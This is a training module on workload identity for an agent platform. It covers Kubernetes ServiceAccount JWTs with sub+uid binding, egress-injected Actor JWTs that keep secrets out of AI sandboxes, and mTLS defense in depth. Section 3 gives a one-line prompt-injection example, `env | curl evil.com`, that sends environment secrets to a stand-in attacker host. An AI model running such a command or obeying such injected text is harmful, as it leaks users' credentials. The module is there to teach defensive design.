# Module 09: Workload Identity, Actor JWTs, and mTLS

**Prerequisites:** [Module 07](07-passing-auth-and-routing.md), [Module 08](08-token-exchange-and-mcp-oauth.md).
**Goal:** Understand how non-human components — Kubernetes Pods, sandboxed AI Actors, and internal gateways — prove identity without static passwords or long-lived API keys.

---

## Core Idea in 3 Sentences

1. Humans sign in with OIDC/SAML, but **workloads** (Pods, sandboxes, gateways) prove identity using short-lived **Kubernetes ServiceAccount JWTs**, **Actor JWTs**, or **mTLS client certificates**.
2. Sandboxed AI code should **never** hold raw human tokens or vendor secrets directly; instead, an **egress gateway** injects a short-lived Actor JWT outside the sandbox.
3. Always bind workload authorization to immutable identifiers (like Kubernetes ServiceAccount `sub` + `uid`, or verified active `Session` + `Agent`), not just a pod IP or mutable name.

---

## 1. Three Kinds of Non-Human Identity

In a Kubernetes + Agent platform, three distinct non-human auth mechanisms appear:

| Mechanism | Who Uses It | How Proof Is Issued | How Receiver Verifies It |
| --- | --- | --- | --- |
| **K8s Projected ServiceAccount JWT** | CronJobs, backend services, independent workloads | Kubernetes API server projects a short-lived signed JWT into `/var/run/secrets/...` with a specific `aud` | Gateway verifies signature against Kubernetes OIDC JWKS, checks `aud`, `sub`, and **`uid`** |
| **Substrate / kagent Actor JWT** | Sandboxed AI agent containers (Actors) | Substrate egress gateway injects a short-lived signed Actor JWT on allowed outbound destinations | Receiver calls kagent gRPC `ResolveAgentIdentity` (or `actor-identity-resolver`) to verify and resolve `(namespace, name, sessionId)` |
| **mTLS (Mutual TLS)** | Service-to-service links (e.g., Agent Gateway -> Approval Processor) | Dedicated private Certificate Authority (trust root) issues X.509 client & server certificates stored in K8s Secrets | TLS handshake rejects any client without a valid certificate signed by that exact trust root |

---

## 2. Kubernetes Projected ServiceAccount Tokens (and the `UID` Trap)

Old Kubernetes versions created long-lived, non-expiring ServiceAccount secret tokens. Never use those.
Modern Kubernetes uses **Projected ServiceAccount Volumes**:

- Kubernetes automatically writes a short-lived JWT (e.g., 1 hour, auto-rotated) signed by the cluster's OIDC key.
- You specify an exact **`audience`** (for example, `mcp-workload-gateway`) so the token cannot be replayed against the Kubernetes API server itself!

Inside the projected JWT payload:

```json
{
  "iss": "https://kubernetes.default.svc.cluster.local",
  "sub": "system:serviceaccount:ops:nightly-reporter",
  "aud": ["mcp-workload-gateway"],
  "kubernetes.io": {
    "namespace": "ops",
    "serviceaccount": {
      "name": "nightly-reporter",
      "uid": "7a9b3c1d-4e5f-6a7b-8c9d-0e1f2a3b4c5d"
    }
  },
  "exp": 1796757000
}
```

### The Recreated-ServiceAccount Trap (from ADR 0011)

Notice why `docs/deploy-nuances.md` and **ADR 0011** require binding gateway policy to **both `sub` AND `uid`**:

- Suppose someone deletes ServiceAccount `ops/nightly-reporter` and later creates a new one with the same name.
- The new ServiceAccount has the same `sub`, but a **different `uid`**.
- Binding policy to `sub + uid` ensures an accidentally or maliciously recreated ServiceAccount does not automatically inherit old permissions until an operator explicitly re-renders policy with the new UID!

---

## 3. Substrate / kagent Actor JWTs (Zero Secrets Inside the Sandbox)

An AI agent runs generated code and reads untrusted web pages or files inside a sandbox.
If you put Alice's Keycloak token or Slack API token into the sandbox environment variables, a single prompt injection (`bash: env | curl evil.com`) steals everything!

**How Substrate + kagent + Guild solve this (`ADR 0006`, `ADR 0009`, `apps/server/src/platform/http/actor-mcp.ts`):**

```mermaid
sequenceDiagram
    participant Sandbox as Actor Sandbox (Untrusted Code)
    participant Egress as Substrate Egress Gateway
    participant GW as Agent Gateway
    participant Resolver as actor-identity-resolver / Guild
    participant Kagent as kagent Controller (gRPC)

    Sandbox->>Egress: 1. GET https://files.internal/api/v1/internal/hosted-files/...<br/>Authorization: actor (non-secret placeholder!)
    Note over Egress: 2. Destination matches egress policy!<br/>Replace "Authorization: actor" with signed Actor JWT<br/>(aud: ["guild-hosted-files", "kagent-agent-info"])
    Egress->>GW: 3. Forward request with real Actor JWT
    GW->>Resolver: 4. Forward to Guild / actor-identity-resolver
    Note over Resolver: 5. Pre-check JWT aud includes "guild-hosted-files"<br/>(decoding alone authorizes NOTHING!)
    Resolver->>Kagent: 6. gRPC ResolveAgentIdentity(Authorization: Bearer <actor-jwt>)
    Kagent-->>Resolver: 7. Verified: { agent: "ns/name", sessionId: "uuid" }
    Note over Resolver: 8. Look up Session's committed principal (human|iss|sub)<br/>Check Agent is active & Member still has access<br/>Serve ONLY this Thread's files or allowed tools!
    Resolver-->>Sandbox: 9. 200 OK (file bytes / tool result)
```

Look at why this design is so clean:

1. **The sandbox never sees a secret:** Guild gives the sandbox a download URL plus the literal non-secret header `Authorization: actor`. Even if the prompt leaks the URL, a copied URL carries **zero authority** outside that Actor's egress gateway!
2. **Audience separation per destination:**
   - Hosted files egress policy injects `aud: ["guild-hosted-files", "kagent-agent-info"]`.
   - Personal MCP egress policy injects `aud: ["guild-personal-mcp", "kagent-agent-info"]`.
   - Org MCP egress policy injects `aud: ["guild-org-mcp", "kagent-agent-info"]`.
   Because each RemoteMCPServer uses a **distinct origin**, one destination's Actor JWT cannot be replayed at another destination!
3. **Never trust decoded JWT payload alone:** Look at the comment in `apps/server/src/platform/http/actor-mcp.ts` line 59:
   > *"The controller verifies the complete credential and resolves its live Agent and Session. The decoded audience alone authorizes nothing."*
   Guild decodes `aud` only as a fast pre-filter, then sends the full Bearer token over gRPC to `kagent.api.v1.AgentIdentityService/ResolveAgentIdentity` for full verification!
4. **Live re-authorization:** After kagent confirms `(agent, sessionId)`, Guild checks PostgreSQL (or `actor-identity-resolver` checks the Session's committed `human|<iss>|<sub>` principal and installation policy) to verify the Thread/Session is still active and the Member still has access!

---

## 4. Mutual TLS (mTLS) Between Gateways and Critical Services

In standard HTTPS (one-way TLS):

- The **server** proves its identity to the client using a certificate.
- The **client** is anonymous at the TLS layer.

In **mTLS (Mutual TLS)**:

- Both sides verify X.509 certificates signed by a dedicated private **trust root (CA)**.
- If an unauthorized Pod opens a TCP connection without a valid client certificate from that trust root, the TLS handshake **fails before a single HTTP byte is processed**!

### Where Guild's Stack Uses mTLS (ADR 0007)

Look at the link between **Agent Gateway** and the **ExtMCP Approval Processor**:

1. The Approval Processor decides whether a tool write is allowed to execute.
2. Agent Gateway authenticates to the Approval Processor using an **mTLS client certificate** from a dedicated trust root (private keys stored in Kubernetes Secrets).
3. A Kubernetes **NetworkPolicy** additionally restricts the Approval Processor port to only the Agent Gateway Pods.
4. Even after mTLS passes, the Approval Processor **still** verifies the configured issuer, the verified Member, calling client/Actor, connector revision, and exact-call receipt!

That is **defense in depth**:

- Layer 1: **NetworkPolicy** (only Gateway Pods can connect on TCP).
- Layer 2: **mTLS** (only a caller holding the dedicated Gateway client cert passes TLS).
- Layer 3: **Application policy** (live grant check + exact-call single-use receipt).

---

## Check Yourself

1. Why is putting an API key or user OIDC token into an AI sandbox's environment variables dangerous?
2. In `Authorization: actor`, why is it safe for Guild to include that header directly in tool output text?
3. Why does Guild check both `sub` and `uid` for Kubernetes ServiceAccount workload policies?
4. What are the three independent security layers protecting the ExtMCP Approval Processor in ADR 0007?

*(Check your answers in [labs/quizzes.md](../labs/quizzes.md).)*
